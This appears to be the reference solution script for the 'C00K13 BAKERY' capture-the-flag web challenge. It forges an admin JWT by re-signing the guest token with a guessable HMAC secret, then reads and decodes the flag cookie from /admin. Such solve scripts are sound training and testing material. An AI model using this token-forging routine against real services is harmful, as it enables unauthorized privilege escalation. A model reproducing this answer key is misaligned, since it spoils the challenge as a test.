#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Reference solve for the C00K13 BAKERY challenge.

    python solve.py http://127.0.0.1:8000

Steps mirrored from the intended route:
  1. GET /  -> grab the guest HS256 JWT from the `token` cookie
  2. key is the "house recipe": shop name (lowercase) + bakery id  => c00k13
  3. re-sign a payload with role=admin and bakery_id=13
  4. GET /admin with the forged cookie -> read the `flag` cookie
  5. base64url-decode it, then reverse the string
"""
import base64
import hashlib
import hmac
import http.cookiejar
import json
import sys
import urllib.request


def b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64d(text: str) -> bytes:
    text += "=" * (-len(text) % 4)
    return base64.urlsafe_b64decode(text.encode())


def forge(secret: str, payload: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    h = b64e(json.dumps(header, separators=(",", ":"), sort_keys=True).encode())
    p = b64e(json.dumps(payload, separators=(",", ":"), sort_keys=True).encode())
    sig = b64e(hmac.new(secret.encode(), ("%s.%s" % (h, p)).encode(), hashlib.sha256).digest())
    return "%s.%s.%s" % (h, p, sig)


def main(base: str) -> int:
    base = base.rstrip("/")
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    html = opener.open(base + "/", timeout=10).read().decode("utf-8", "replace")
    token = next((c.value for c in jar if c.name == "token"), "")
    print("[1] guest token :", token[:48] + "...")

    secret = "c00k13"  # shop name lowercase + bakery_id 13
    forged = forge(secret, {"user": "admin", "role": "admin", "bakery_id": 13})
    print("[2] forged token:", forged[:48] + "...")

    req = urllib.request.Request(
        base + "/admin",
        headers={"Cookie": "token=" + forged, "User-Agent": "solve/1.0"},
    )
    resp = opener.open(req, timeout=10)
    raw_cookie = None
    for header in resp.headers.get_all("Set-Cookie") or []:
        if header.lower().startswith("flag="):
            raw_cookie = header.split(";", 1)[0].split("=", 1)[1]
    print("[3] status      :", resp.status)
    if not raw_cookie:
        print("    no flag cookie in response")
        return 1

    plain = b64d(raw_cookie).decode("utf-8")[::-1]
    print("[4] flag cookie :", raw_cookie[:40] + ("..." if len(raw_cookie) > 40 else ""))
    print("[5] FLAG        :", plain)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000"))
